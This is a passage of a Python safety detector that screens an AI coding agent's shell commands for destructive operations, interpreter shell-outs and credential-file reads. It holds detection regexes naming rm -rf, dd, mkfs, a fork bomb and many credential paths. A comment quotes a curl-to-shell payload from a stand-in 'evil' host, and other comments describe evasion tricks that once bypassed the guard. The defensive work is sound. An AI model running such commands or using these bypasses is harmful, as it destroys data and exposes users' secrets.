#!/usr/bin/env python3
"""Unified safety detector — combines shell-wrapper, env-file, and exfiltration
detection in a single Python process. Called by safety.sh.

Reads CMD env var. Prints first-match reason on stdout, then exits.
Empty output = clean.
"""
from __future__ import annotations

import fnmatch
import os
import re
import shlex
import sys
import threading
import time

# Self-imposed wall-clock cap, because the caller's cap does not exist on macOS.
#
# safety.sh used to wrap this in `gtimeout 0.5` / `timeout 0.5` and fell back to NO
# wrapper when neither is installed — which is the default macOS state, since
# `timeout` ships with GNU coreutils and macOS has neither. So the comment there
# promises a 500ms cap that, on a stock Mac, does not exist: this scanner runs
# unbounded and a pathological regex runs until Claude Code kills the whole hook.
# Measured on a real install: 12 safety.sh timeouts in 30 days, each burning the
# full 15s registered timeout and blocking the tool call behind it.
#
# A thread-based watchdog needs no external binary and works on every platform,
# unlike signal.SIGALRM which does not exist on Windows. os._exit(0) is abrupt on
# purpose. Since 2026-11-29 an overrun prints the __SC_DETECT_OVERRUN__ sentinel and
# safety.sh turns a non-zero exit or the sentinel into an ASK on a credential path (a DNS
# substitution, a paste-host upload); every other command degrades to the regex verdict
# already computed above it rather than to a phantom deny. The budget is 2 s (it was 0.5 s).
#
# v4.0.11: the overrun is now RECORDED before the exit. Failing open is right and
# stays; being SILENT about it is what was wrong. When this fires, every check in
# this file disappears — and some rules live nowhere else, so the guard is simply
# gone. Measured 2026-09-01 by instrumenting safety.sh to keep the python exit
# code and stderr it normally sends to /dev/null:
#
#     bash -> python, 160 runs per level:  48-way 0, 64-way 1, 96-way 2 open
#     every captured failure:  rc=0  cats=[]  stderr=(empty)
#
# rc=0 with no stdout and no stderr has exactly one source here, since this
# command yields a finding 10 times out of 10 at the default budget: the timer
# below. Roughly 0.6% under heavy load, and invisible — at the time safety.sh collapsed every
# failure mode into `|| PY_REASON=""` (no longer, see above), so a killed scanner and a clean scan look
# identical from the outside. That is the guard/oracle line: a guard may fail
# open quietly, but nothing was left to tell the user the deep scan did not run.
#
# The write is best-effort and swallows every error: this runs on the failure
# path of a security hook, and a broken state directory must never turn an
# overrun into a crash. One short O_APPEND line is atomic enough at this size.
_sc_emitted = threading.Event()
_sc_lock = threading.Lock()


def _sc_write(text):
    """Write straight to fd 1, bypassing the buffered writer, looping on a short write."""
    data = (text + "\n").encode("utf-8", "replace")
    wrote = False
    while data:
        try:
            n = os.write(1, data)
        except OSError:
            if wrote:
                os._exit(0)  # part of the verdict is already out: report it, do not read as a lost verdict
            raise
        wrote = True
        data = data[n:]


def _say(msg):
    """Emit a verdict, and mark that one was emitted.

    The watchdog runs on another thread and cannot see whether the main thread
    already answered. Without this flag the overrun counter recorded a miss on a
    run that HAD produced its verdict, and a count that over-reports is the
    crying-wolf failure.

    2026-11-29, a worse race on the same path: print() into a pipe sits in a
    buffer until exit. A timer firing between the flag and that flush took
    os._exit(0) and discarded the verdict (empty output, so safety.sh allowed a
    credential read), and a timer writing to sys.stdout while the main thread held
    the buffered-writer lock at shutdown aborted Python ("_enter_buffered_busy",
    rc -6, also read as allow). Measured at 0.02-0.05s budgets, 8 parallel runs:
    about 1.5% of runs. Now the verdict goes out with one os.write under a lock the
    watchdog also takes, so it is either fully written before the watchdog looks or
    the watchdog writes the sentinel instead; neither touches sys.stdout.
    """
    with _sc_lock:
        _sc_emitted.set()
        try:
            _sc_write(msg)
        except OSError:
            os._exit(1)  # a lost verdict must not read as a clean scan: rc != 0 asks in safety.sh


def _sc_note_overrun():
    with _sc_lock:
        if _sc_emitted.is_set():
            return  # the verdict is already on fd 1; the main thread is exiting normally
        _sc_note_overrun_locked()


def _sc_note_overrun_locked():
    try:
        _root = os.environ.get("SUPERCHARGER_STATE") or os.path.expanduser(
            "~/.claude/supercharger"
        )
        _scope = os.path.join(_root, "scope")
        os.makedirs(_scope, exist_ok=True)
        # Session id and a command hash (never the command: it may hold a secret)
        # let a cluster of overruns be traced to one session or one slow input.
        # hashlib is imported here so the fast path never pays for it.
        import hashlib
        _h = hashlib.sha256(os.environ.get("CMD", "").encode("utf-8", "replace")).hexdigest()[:12]
        _sid = re.sub(r"[^0-9A-Za-z-]", "", os.environ.get("CLAUDE_CODE_SESSION_ID", ""))[:36] or "-"
        with open(os.path.join(_scope, ".detect-overruns"), "a") as _fh:
            _fh.write("%d %.3f %s %s\n" % (int(time.time()), _BUDGET_S, _sid, _h))
    except Exception:
        pass
    # Tell safety.sh the scan was cut short, so a killed scan is not read as a clean
    # one. It decides what that means: on a credential path it asks.
    try:
        _sc_write(_SC_OVERRUN)
    except Exception:
        pass
    os._exit(0)


_SC_OVERRUN = "__SC_DETECT_OVERRUN__"


_BUDGET_S = float(os.environ.get("SUPERCHARGER_DETECT_BUDGET_S", "2"))
if _BUDGET_S > 0:
    _wd = threading.Timer(_BUDGET_S, _sc_note_overrun)
    _wd.daemon = True
    _wd.start()

cmd = os.environ.get("CMD", "")
# 2026-11-23: safety.sh sends `raw NUL cmd NUL code` on stdin (CMD_RAW_STDIN=1). Env values
# are rewritten by Git Bash on the way to native Windows python: `/tmp/h` became `C:/.../h`
# and `open("/etc/x")` became `open("C:/Program Files/Git/etc/x")`. CMD/CMD_CODE env stay
# as the fallback for direct callers. Read at startup, so the writer never meets a closed pipe.
cmd_raw = ""
if os.environ.get("CMD_RAW_STDIN") == "1":
    _parts = sys.stdin.buffer.read().decode("utf-8", "replace").split("\0")
    cmd_raw = _parts[0]
    if len(_parts) == 3:
        cmd = os.environ["CMD"] = _parts[1]
        os.environ["CMD_CODE"] = _parts[2]
if not cmd:
    sys.exit(0)


# ──────────────────────────────────────────────────────────────────────────
# 1. Shell wrapper detection (python -c / node -e / perl -e / ruby -e / dash -c / ksh -c / fish -c)
# ──────────────────────────────────────────────────────────────────────────

_PATH_CONT = r"(?![/A-Za-z0-9._-])"
_DANGEROUS_TARGET = (
    r"(?:/" + _PATH_CONT
    + r"|/\*"
    + r"|~" + _PATH_CONT
    + r"|\$HOME"
    + r"|\.\." + _PATH_CONT
    + r")"
)
# The home directory spelled as an expression: perl $ENV{HOME} (bare or quoted), node/bun
# homedir() (also destructured), process.env.HOME / ['HOME'], Deno.env.get("HOME") with an optional `!`.
_HOME_EXPR = (
    r"(?:['\"]?\$ENV\{\s*['\"]?HOME['\"]?\s*\}/?['\"]?"
    r"|\b(?:(?:os|require\(\s*['\"](?:node:)?os['\"]\s*\))\.)?homedir\(\)"
    r"|Deno\.env\.get\(\s*['\"]HOME['\"]\s*\)!?"
    r"|process\.env(?:\.HOME\b|\[\s*['\"]HOME['\"]\s*\]))"
)
_WRAPPER_DESTRUCT = [
    r"rm\s+-[a-zA-Z]*[rR][a-zA-Z]*[fF]?\s+" + _DANGEROUS_TARGET,
    r"rm\s+-[a-zA-Z]*[fF][a-zA-Z]*[rR]?\s+" + _DANGEROUS_TARGET,
    # 2026-11-24: the stdlib delete APIs are the sibling of the `rm -rf` arm above
    # (python shutil.rmtree, node fs.rmSync, ruby FileUtils.rm_rf, rust-style
    # remove_dir_all), same dangerous-target rule: root, home, `..`.
    # 2026-11-25: + perl remove_tree, deno Deno.remove(Sync), and a home directory spelled
    # as an expression (perl $ENV{HOME}, node/bun homedir(), Deno.env.get("HOME")).
    r"\b(?:rmtree|rmSync|rmdirSync|rm_rf|rm_r|remove_entry|removeSync|remove_dir_all|remove_tree|promises\.rm|Deno\.remove(?:Sync)?)\s*\(\s*"
    r"(?:(?:os\.path\.expanduser\(\s*)?['\"]?" + _DANGEROUS_TARGET
    + r"|" + _HOME_EXPR + r"\s*[,)])",
    # Bun.file(<root|home>).delete() and perl `unlink glob("~/*")`: same targets.
    r"\bBun\.file\(\s*(?:['\"]?" + _DANGEROUS_TARGET + r"[^)]*|" + _HOME_EXPR + r"\s*)\)\s*\.(?:delete|unlink)\s*\(",
    r"\bunlink\s*\(?\s*glob\s*\(\s*['\"](?:~|\$ENV\{\s*['\"]?HOME['\"]?\s*\})?/\*",
    r"git\s+reset\s+--hard",
    r"git\s+clean\s+-[fdFD]+",
    r"git\s+checkout\s+\.",
    r"git\s+push\s+.*--force.*\b(main|master)\b",
    r"mkfs\.",
    r"dd\s+if=",
    r">\s*/dev/sd",
    r"chmod\s+(-R\s+)?777\s+/",
    r":\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:",
]
_INTERPRETERS = [
    # 2026-10-27: clustered flags (`python -vc`, `perl -we`, `node -pe`) passed the
    # bare-flag forms (cc-safety-net corpus).
    (r"(?:^|[\s;&|])python[23]?(?:\.\d+)?\s+(?:-[a-zA-Z]+\s+)*-[a-zA-Z]*c\s+", "python -c"),
    # 2026-11-25: any option word before -e (`perl -MFile::Path=remove_tree -e`).
    (r"(?:^|[\s;&|])(?:perl|ruby)\s+(?:-[^\s;&|]+\s+(?:(?!(?:perl|ruby)\b)[^-\s;&|][^\s;&|]*\s+)?)*-[a-zA-Z]*[eE]\s+", "perl/ruby -e"),
    # v2.7.3: cover node's print/eval long forms, not just -e.
    (r"(?:^|[\s;&|])node\s+(?:-[a-zA-Z]*[ep]|--eval|--print)\s+", "node -e/--eval"),
    (r"(?:^|[\s;&|])(?:dash|ksh|fish)\s+-c\s+", "dash/ksh/fish -c"),
    # v2.7.3: CVE-2026-40933 / -30625 class — an allowed interpreter accepts a
    # flag that turns it into an arbitrary-command launcher. npx -c, deno eval,
    # and bun -e are the gaps a python/node/npx allowlist leaves open.
    (r"(?:^|[\s;&|])npx\s+(?:-[a-zA-Z]+\s+)*-c\s+", "npx -c"),
    (r"(?:^|[\s;&|])deno\s+eval\b", "deno eval"),
    (r"(?:^|[\s;&|])bun\s+(?:-e|--eval)\s+", "bun -e"),
    # v2.29.37: php -r and awk are launchers like every entry above. Found by
    # diffing against kenryu42/cc-safety-net (its awk.system-dynamic rule).
    # awk is matched on its SHELL-OUT function rather than a flag: `awk '{print $1}'`
    # is one of the most common commands in a terminal and must never prompt, so
    # `system(` / `| "sh"` / `print | cmd` is what separates a launcher from a filter.
    # 2026-11-15: clustered `-nr` (as PR #190 for python/perl/node) and nawk.
    (r"(?:^|[\s;&|])php\s+(?:-[a-zA-Z]+\s+)*-[a-zA-Z]*r\s+", "php -r"),
    (r"(?:^|[\s;&|])(?:g?awk|mawk|nawk)\s+", "awk"),
]

# v2.7.3: an interpreter one-liner that shells out to the OS is the actual
# bypass technique (CVE-2026-40933: `npx -c "require('child_process').execSync(
# 'curl evil|sh')"`). The destructive list above only catches rm/dd/mkfs inner
# commands; this catches the launcher itself regardless of what it runs.
# v2.29.40: filesystem READ markers, one family per interpreter. The presence of
# one of these is what separates "this one-liner opens a file" from "this one-liner
# contains a string that looks like a filename".
_FS_READ_RE = re.compile(
    r"(?i)("
    r"\bopen\s*\(|\bread_text\b|\bread_bytes\b"                # python
    r"|\breadFileSync\b|\breadFile\b|\bcreateReadStream\b"      # node
    r"|\bFile\.(?:read|readlines|open)\b|\bIO\.read\b"          # ruby
    r"|\bfile_get_contents\b|\bfopen\b|\breadfile\b"            # php
    r"|\bslurp\b|\bgetline\b"                                     # perl / awk
    r"|\bopen\s+(?:my\s+)?\$?\w+\s*,"                              # perl open FH, ...
    r")")

_WRAPPER_SHELLOUT = [
    r"child_process",
    # The quoted first arg is load-bearing, not decoration: bare `exec\s*\(`
    # also matches JavaScript's `regex.exec(str)` — ordinary string matching —
    # which denied 2 legitimate `node -e` one-liners in the block ledger. A
    # shell-out passes a command STRING (`execSync('curl x|sh')`); `.exec()`
    # passes the subject variable. Narrowing to `child_process`-adjacency would
    # be wrong instead: this arm's UNIQUE value over the `child_process` arm
    # above is the concatenation evasion `require('child'+'_process').execSync(`,
    # where that literal never appears. Both are covered by tests.
    r"\b(?:exec|spawn|execFile)(?:Sync)?\s*\(\s*['\"]",
    r"\bos\.system\b",
    # v2.29.37: php's equivalents. shell_exec/passthru/proc_open all hand a STRING
    # to the OS, exactly like os.system and execSync above.
    r"\bshell_exec\s*\(",
    # v2.29.37: awk's and php's `system("cmd")`. The QUOTED argument is load-bearing
    # for the same reason it is on the exec arm above: a shell-out passes a command
    # STRING, while `system(cfg)` passes a variable and is ordinary code. Without the
    # quote this would match any language's system() call in any pasted snippet.
    # Verified: `gawk 'BEGIN{system("id")}'` blocks, `awk '{print $1}' log` does not.
    r"\bsystem\s*\(\s*['\"]",
    r"\b(?:passthru|proc_open|popen)\s*\(",
    r"\bos\.popen\b",
    # v2.22.8: catch aliased / indirect os shellout — `import os as o; o.system(`,
    # `__import__('os').system(`, `getattr(os,'system')(`. The `\bos\.system\b`
    # and the bare-`system(` patterns missed a dot-prefixed alias.
    r"\.(?:system|popen)\s*\(",
    r"getattr\s*\([^)]*['\"](?:system|popen|call|run|Popen|check_output)['\"]",
    r"\bsubprocess\.(?:Popen|run|call|check_output|check_call|getoutput)\b",
    r"\bDeno\.(?:run|Command)\b",
    r"(?:^|[^\w.])system\s*\(",
]


def check_shell_wrapper(c: str) -> str | None:
    for wrap_re, label in _INTERPRETERS:
        m = re.search(wrap_re, c)
        if not m:
            continue
        inner = c[m.end():]
        if inner and inner[0] in ("'", '"'):
            inner = inner[1:]
        for p in _WRAPPER_DESTRUCT:
            if re.search(p, inner, re.IGNORECASE):
                return f"destructive command hidden in {label} wrapper"
        for p in _WRAPPER_SHELLOUT:
            if re.search(p, inner):
                return f"OS shell-out hidden in {label} wrapper"
        # v2.29.40: a credential file read from INSIDE the code string. Every rule
        # for sensitive paths keys on a shell READER beside the path (cat/head/
        # grep), and an interpreter one-liner has none -- the read is a function
        # call. Measured: `cat` on a dotenv or an aws credentials file was denied
        # while the python, node, ruby, perl and php equivalents all passed.
        #
        # The FILESYSTEM MARKER is required, not merely the path. Matching a path
        # literal alone would fire on any one-liner that happens to mention
        # something like config.key -- the same over-match that made `.keys()` a
        # false positive before the group terminator was added. Borrowed from
        # kenryu42/cc-safety-net, which treats an inline path as data only when the
        # surrounding code carries no filesystem or execution marker.
        if _FS_READ_RE.search(inner) and _SENSITIVE_NAME_RE.search(inner):
            return f"credential file read from inside a {label} code string"
    return None


# ──────────────────────────────────────────────────────────────────────────
# 2. .env file access detection
# ──────────────────────────────────────────────────────────────────────────

_ENV_FILE_RE = r"(^|[\s/=:<\'\"])\.env(\.[a-zA-Z0-9_-]+)?(?=[\s\'\")\]]|$)"
_SAFE_TEMPLATES = (".env.example", ".env.template", ".env.sample", ".env.dist")

# Start a `[\w...]+`-led name alternative only at a name start (else a long run rescans from every
# offset: quadratic, KNOWN-ISSUES #10), or right after `.pub` (`id_rsa.pub*x.pem` still hits `*x.pem`).
# Any future `[\w...]+`-led alternative must use these constants.
_NAME_ANCHOR = r"(?:(?<![\w.*-])|(?<=\.pub))"
_NAME_ANCHOR_NOSTAR = r"(?:(?<![\w.-])|(?<=\.pub))"

# Extended sensitive file/dir patterns (claudekit-inspired)
_SENSITIVE_NAME_RE = re.compile(
    r"(?i)(?:"
    # `(?:rc)?` is not decoration: `.envrc` (direnv, holds secrets) only ever matched
    # because the pattern was unbounded, so adding the terminator below without this
    # would silently DROP that file from the sensitive set.
    # v2.26.65: `process.env` / `import.meta.env` are property accesses, not files, and
    # any command mentioning one (`grep -rn "process.env" src/`) was denied as
    # "sensitive file access". Excluded by name rather than by a left boundary: a
    # general `(?<!\w)` here reads well and is WRONG, because it also stops matching
    # `prod.env`, `backup.env`, `staging.env` — real credential files whose names are
    # syntactically identical to the idioms. Measured: the boundary version cleared the
    # two FPs and silently allowed three of those. Only the idioms are excluded.
    # v4.1.6 (F2): the template suffixes are excluded HERE too. check_env_file
    # and env-file-guard.sh both allow the .example template by name; this arm
    # did not, so reading it denied through the reader rule while the two rules
    # written to permit it looked correct. A template is placeholders by
    # definition and every repo ships one. .envrc is unaffected: the lookahead
    # sits after the optional `rc`, and a .production variant still matches.
    # 4.3.21: and their regex-escaped spellings (process\.env in an rg/sed/perl
    # pattern), where the backslash sat between the name and the dot.
    r"(?<!process)(?<!meta)(?<!process\\)(?<!meta\\)\.env(?:rc)?"
    r"(?!\.(?:example|template|sample|dist)(?![a-zA-Z0-9_-]))"
    # 2026-11-24: a template with a middle part (`.env.local.example`) is a template too.
    r"(?!(?:\.[a-zA-Z0-9_-]+)?\.(?:example|template|sample|dist)(?![a-zA-Z0-9_.-]))"
    r"(?:\.[a-zA-Z0-9_-]+)?"
    r"|\.npmrc|\.pypirc|\.pgpass|\.my\.cnf|\.netrc|\.authinfo(?:\.gpg)?|\.git-credentials"
    # v2.9.17: registry / package-manager credential stores (from efij Stallion)
    r"|\.docker/config\.json|\.dockercfg|containers/auth\.json|\.cargo/credentials(?:\.toml)?|\.gem/credentials|(?:^|[/\s])pip\.conf"
    # v2.29.37: ~/.aws/credentials was NOT here. The gate lists *aws* so the detector
    # ran, then matched nothing -- every reader allowed it while the Read channel
    # blocked it. Cross-channel drift in the direction the first probe did not test.
    r"|\.aws/credentials"
    # 2026-11-19 (avhn/secret replay): Terraform Cloud API token and the Vault CLI token.
    r"|\.terraform\.d/credentials\.tfrc\.json|\.vault-token(?![\w.-])"
    # 2026-11-11: the sops age private key (aidevops delta, adjacent find).
    r"|sops/age/keys\.txt"
    # Credential stores with distinctive extensions: a password database and a Java
    # keystore are never anything else, so the extension alone is safe to match.
    r"|" + _NAME_ANCHOR + r"[\w.*-]+\.(?:kdbx|keystore)"
    # PATH-scoped, deliberately. hosts.yml / auth.json / config.json are generic
    # names -- matching them by basename would fire on ordinary project files. The
    # secret is the LOCATION, so that is what the pattern requires.
    r"|\.config/gh/hosts\.yml|\.claude\.json|\.codex/auth\.json|\.cursor/config\.json"
    # v4.2.0: AI-agent token stores -- same list as env-file-guard.sh.
    r"|\.claude/\.credentials\.json|\.gemini/oauth_creds\.json|github-copilot/(?:apps|hosts)\.json|opencode/(?:auth|opencode)\.jsonc?|opencode/auth\.json"
    # v2.10.4: kubeconfig read parity — Read channel bypassed the Bash guard
    r"|\.kube/config|(?:^|/)kubeconfig(?![\w.-])"
    # 2026-10-31: system password hashes (pi-automode-classifier Permission corpus).
    r"|/etc/g?shadow(?![\w.-])"
    r"|id_rsa[a-zA-Z0-9_.-]*|id_dsa[a-zA-Z0-9_.-]*|id_ecdsa[a-zA-Z0-9_.-]*|id_ed25519[a-zA-Z0-9_.-]*"
    r"|" + _NAME_ANCHOR + r"[\w.*-]+\.(?:ppk|pem|key|crt|cer|p12|pfx)"
    r"|wallet\.dat|wallet\.json|" + _NAME_ANCHOR + r"[\w.*-]+\.wallet"
    # v4.0.20: the extension is a STORE format, not anything at all. `secrets?\.`
    # followed by `[a-zA-Z0-9_-]+` matched every file whose name merely mentions
    # secrets — a script, a module, a doc — and a property access besides.
    # Measured over 33,975 distinct real commands, the rule matched 10 distinct
    # strings:
    #
    #     still matched  credentials.cfg  credentials.json  credentials.toml
    #                    secrets.json     secrets.yaml      secrets.yml
    #     dropped        Secret.length    secret.py   secrets.py   secrets.sh
    #
    # Every dropped one is code, docs, or an attribute lookup; every kept one is a
    # credential store.
    #
    # The list came from the corpus and was WRONG, and the suite caught it: gcloud
    # keeps `credentials.db` (sqlite), which appears in none of those 33,975
    # commands and in six existing assertions. "Zero losses" was true of the
    # corpus and false of the product. A corpus measures what someone HAPPENS TO
    # RUN; the tests encode what the guard must COVER, and only the second is the
    # contract. db/sqlite/tokens/dat/keyring/store/p12/jks are here for that
    # reason, not because anything in the corpus needed them.
    #
    # The objection worth answering: a Python project CAN put `API_KEY = "..."` in
    # a secrets.py. Reading it is still guarded — the NAME rule is a coarse proxy,
    # the CONTENT scan is the precise check, and it is unchanged. Verified:
    # output-secrets-scanner on a secrets.py carrying real keys fires
    # (pattern 0,3,5 of 28); on one carrying none, it stays silent.
    r"|secrets?\.(?:json|ya?ml|toml|ini|cfg|conf|env|properties|txt|enc|age|gpg|asc|vault|tfvars|db|sqlite3?|tokens?|dat|keyring|store|p12|jks)(?![a-zA-Z0-9_-])"
    r"|credentials\.(?:json|ya?ml|toml|ini|cfg|conf|env|properties|txt|enc|age|gpg|asc|vault|tfvars|db|sqlite3?|tokens?|dat|keyring|store|p12|jks)(?![a-zA-Z0-9_-])"
    # v2.10.1: terraform var files (DB passwords / cloud creds / API keys) +
    # token stores (from chuckreynolds/claude-secret-guardrails)
    r"|" + _NAME_ANCHOR + r"[\w.*-]*\.tfvars|" + _NAME_ANCHOR + r"[\w.*-]*\.tokens\.json"
    # 2026-09-13 (from AhmadShayan/claude-code-guardrails): cloud service-account
    # keys by name. A GCP service-account key, a Firebase admin SDK key, and a
    # Google OAuth client-secret file are always secrets — reading one dumps a
    # private key or client credentials. The distinctive name is the whole signal.
    r"|" + _NAME_ANCHOR_NOSTAR + r"[\w.-]*(?:service[-_]?account|firebase-adminsdk)[\w.-]*\.json"
    r"|client_secret[\w.-]*\.json"
    # v2.25.3: ONE terminator for the whole group. Nearly every alternative here was
    # unbounded, so each matched inside a longer identifier and any reader command
    # (cat/grep/head/sed/awk) whose arguments contained one was denied as "sensitive
    # file access". Measured: 13 of 13 realistic samples wrongly matched —
    #   Object.keys(cfg) -> Object.key    obj.keys()      -> obj.key
    #   cfg.certificate  -> cfg.cer       x.pemberton     -> x.pem
    #   row.keyword      -> row.key       data.walletsize -> data.wallet
    # `.keys()` alone is ubiquitous in Python and JavaScript.
    #
    # v2.25.2 fixed only the `.env` arm and checked the other `.env` SITES, not the
    # other ALTERNATIVES — so it left twelve of these in place. Applying the boundary
    # to the group instead of arm-by-arm is what makes that mistake unrepeatable.
    #
    # A non-word char still terminates, so real names survive: `cert.pem.bak` (dot),
    # `.env-local` (hyphen), `server.key"` (quote), `id_ed25519` (end).
    r")(?!\w)"
)


# v2.26.68: tools whose FIRST non-flag operand is a pattern/script, not a path.
# `grep -rn "config.key" src/` was denied as "sensitive file access: config.key",
# because the search pattern was scanned as if it named a file. Same class as the
# `process.env` fix in v2.26.65 — and found by auditing the OTHER ARMS of that same
# regex, which that fix did not do. `.key`, `.cer` and `.pem` are ordinary property
# names, so the arm matched `config.key`, `tls.cer`, and so on.
#
# Fixed by syntax rather than by another name list: for these tools the first operand
# is defined by the tool's own grammar to be a pattern, so dropping it is exact and
# does not need to guess. Crucially it is NOT a general "ignore quoted text" rule —
# `grep -rn foo "secrets.json"` still denies, because there the first operand is the
# pattern `foo` and the sensitive name is a genuine FILE argument.
# v4.0.31 — KNOWN-ISSUES #5: a sensitive path bound to a variable.
#
# Every rule below pairs a reader with a path that appears LITERALLY in the same
# segment. Bind the path first and both halves look clean: the assignment segment
# has no reader, the reading segment has no path.
#
#     F=<dotenv>; cat $F     was allowed
#     cat <dotenv>           blocked
#
# The entry left this open because variable tracking is where false positives come
# from — a value followed across segments and mis-tracked becomes a block on
# ordinary work. What makes it safe is refusing to track most of them: a binding is
# substituted ONLY when its value is already a sensitive filename. An expansion can
# then only ever insert a token the detector blocks literally. It cannot mask one,
# cannot invent a path shape that was not already denied, and cannot fire on its own
# — a reader command is still required by the rules downstream.
#
# Applied once before the dispatch chain rather than inside check_sensitive_read:
# all eight checks read the same command string and every one of them had the same
# blind spot. One substitution in the shared path is a smaller diff than eight, and
# fixing only the check the entry names leaves `tar`, `curl -T` and the rest
# evadable by the identical trick.
#
# Scope is deliberately one command string: no state across tool calls, no reading
# through files or command substitution. `A=.en; B=v; cat $A$B` is NOT reassembled,
# and the test file says so out loud — this raises the cost of a deliberate evasion
# without claiming to close it, which is what #5 still records.
_BINDING_RE = re.compile(
    r"""(?:^|[;&|(]|\s)(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)=('[^']*'|"[^"]*"|[^\s;&|)]+)""")
_VAR_USE_RE = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)")


def _expand_sensitive_bindings(c: str) -> str:
    """Substitute $VAR where VAR was bound to a sensitive filename in the same command."""
    bindings = {}
    for m in _BINDING_RE.finditer(c):
        val = m.group(2)
        if val[:1] in ("'", '"') and val[-1:] == val[:1] and len(val) >= 2:
            val = val[1:-1]
        # The whole safety argument is this line: anything else is left alone, so a
        # substitution can only ever ADD a token that is already blocked literally.
        if _SENSITIVE_NAME_RE.search(val):
            bindings[m.group(1)] = val          # later binding wins, as the shell does
    if not bindings:
        return c
    return _VAR_USE_RE.sub(
        lambda m: bindings.get(m.group(1) or m.group(2), m.group(0)), c)


_PATTERN_READERS = {"grep", "egrep", "fgrep", "rg", "ag", "ack", "sed", "awk", "gawk", "findstr", "jq", "look"}


def _drop_first_operand(args: str) -> str:
    """Remove the leading non-flag token (the pattern/script) from an arg string."""
    try:
        toks = shlex.split(args)
    except ValueError:
        # Unbalanced quotes: scan the args untouched. Failing toward MORE scanning is
        # the only safe direction here — dropping tokens we failed to parse would
        # hide real filenames.
        return args
    out, dropped = [], False
    for t in toks:
        if not dropped and not t.startswith("-"):
            dropped = True
            continue
        out.append(t)
    return " ".join(out)


# v4.1.6 (F1): the same drop, applied to a whole command rather than to one
# reader's args. check_sensitive_read strips the pattern operand per match;
# check_env_file tests whole-command regexes, so it needs the stripped command.
# Searching docs FOR the dotenv name opens no such file, and denying it is the
# false-positive shape upstream filed eight issues about (#91681, #91778 and
# siblings). Keep in sync with hooks/env-file-detect.py, which carries the same
# pair for the fork-free Bash path.
_PATTERN_READER_INVOCATION_RE = re.compile(
    r"\b(grep|egrep|fgrep|rg|ag|ack|sed|awk|gawk|findstr|jq)\b(\s+)([\S\s]*?)(?=$|\||;|&&)"
)


def _strip_pattern_operands(c: str) -> str:
    """Drop each pattern-reader's leading pattern/script operand from a command."""
    return _PATTERN_READER_INVOCATION_RE.sub(
        lambda m: m.group(1) + m.group(2) + _drop_first_operand(m.group(3)), c
    )


# v4.1.7: metadata-text commands carry PROSE, not paths. `git commit -m "..."`,
# `git tag -m`, `gh pr create --body` all take human text that legitimately
# mentions credential filenames -- release notes and audit write-ups do it
# constantly in THIS repo.
#
# The exemption for them used to be `re.match(r"^\s*(git\s+commit|...)")`: a
# blanket early-return, anchored to the START of the command. That is wrong in
# both directions at once, and both were measured:
#
#   cd repo && git commit -m '...id_rsa...'   DENIED  - the anchor misses any
#                                                       compound command, and
#                                                       every agent commit is one
#   git commit -m 'x' && cat <secret>         ALLOWED - the early return exempted
#                                                       the WHOLE command, so a
#                                                       real read rode along
#   git commit -m "$(cat <secret>)"           ALLOWED - same, and here the
#                                                       substitution actually RUNS
#
# Fixed by syntax, like _strip_pattern_operands above: drop the metadata segment
# wherever it sits, and scan every other segment normally. A segment containing a
# substitution is NOT dropped -- `$(...)` and backticks execute, so that text is a
# command, not prose, and it stays in front of the detector.
_METADATA_TEXT_RE = re.compile(
    r"(?:^|(?<=[;&|]))"
    r"""(\s*(?:git\s+(?:commit|tag)|gh\s+(?:pr|issue|release)\s+create)\b(?:"(?:[^"\\]|\\.)*"|'[^']*'|[^;&|"'])*)"""
)


def _strip_metadata_text(c: str) -> str:
    """Drop metadata-text segments (commit/tag/PR bodies) from a command."""
    def _drop(m: "re.Match[str]") -> str:
        seg = m.group(1)
        if "$(" in seg or "`" in seg:
            return seg
        return " "
    return _METADATA_TEXT_RE.sub(_drop, c)


# A newline ends the args too (it separates commands, and a heredoc body after it
# is data), except a backslash line continuation. Quoted strings do not cross lines.
# An unquoted `)` ends them as well: a reader inside `$( ... )` stops at its close.
# 2026-12-08 (KNOWN-ISSUES #10): a double quote that cannot close dooms every later one on the line; the tail alternative parses the rest once (quadratic on "\ runs before).
_READER_ARGS = r"""[ \t]+((?:"(?:[^"\\\n]|\\.)*"|'[^'\n]*'|\\\n|&(?!&)|[^|;&"'\n)]|'|"(?:'[^'\n]*'|&(?!&)|[^|;&"'\n)\\]|\\(?!\n)|["'])*)*)"""


# 2026-11-19: a glob the shell expands to a credential file (`~/.docker/c*.json`).
# Expanded the way the shell would, against the filesystem; `**` is skipped (a
# recursive walk on the hot path). Returns a match object like the regex search.
# 2026-11-22: lazily (iglob + islice). glob.glob() built the whole list before the
# [:50] cap, so `cat /*/*/*/*/* ~/.docker/c*.json` ran past the watchdog and was
# allowed. A word with a wildcard in a non-dot directory and no dot component cannot
# hide a credential path any cheaper than it costs to walk, so it is skipped; the
# rest go cheapest first (fewest wildcard components).
_GLOB_DOT_COMPONENT_RE = re.compile(r"(?:^|/)\.[^/.]")


def _glob_wild_dirs(w: str) -> int:
    return sum(1 for part in w.split("/")[:-1] if any(ch in part for ch in "*?["))


def _glob_hits_sensitive(args: str):
    import glob
    from itertools import islice
    words = []
    for w in args.split():
        w = w.strip("'\"")
        if not any(ch in w for ch in "*?[") or "**" in w:
            continue
        if _glob_wild_dirs(w) and not _GLOB_DOT_COMPONENT_RE.search(w):
            continue
        words.append(w)
    base = os.environ.get("CWD") or os.getcwd()
    for w in sorted(words, key=_glob_wild_dirs):
        pat = os.path.expanduser(w)
        try:
            hits = list(islice(glob.iglob(pat if os.path.isabs(pat) else os.path.join(base, pat)), 50))
        except (OSError, ValueError, re.error):
            continue
        for h in hits:
            sm = _SENSITIVE_NAME_RE.search(h.replace(os.sep, "/"))
            if sm:
                return sm
    return None


# 2026-11-19: `a//b` and `a/./b` name the same file as `a/b`; collapse them before any
# path rule runs (`~/.aws//credentials` passed every one). Only after a path char, so
# `https://` and a `./x` operand are untouched.
_PATH_SEP_RUN_RE = re.compile(r"(?<=[\w~.$}-])/(?:\.?/)+")


def _norm_path_seps(c: str) -> str:
    return _PATH_SEP_RUN_RE.sub("/", c)

# 2026-11-22 (#341 review): sed's `e` flag only counts after the FINAL delimiter of an
# s command (`s/x/cat f/e`). Any word with an e after a slash (`s/read the f/x/`)
# read as the flag and denied ordinary edits of docs that mention a secret file.
# 2026-12-07 (KNOWN-ISSUES #9): both alternatives matched a backslash => exponential; `[^\\\n]` keeps newline excluded like the old `.`.
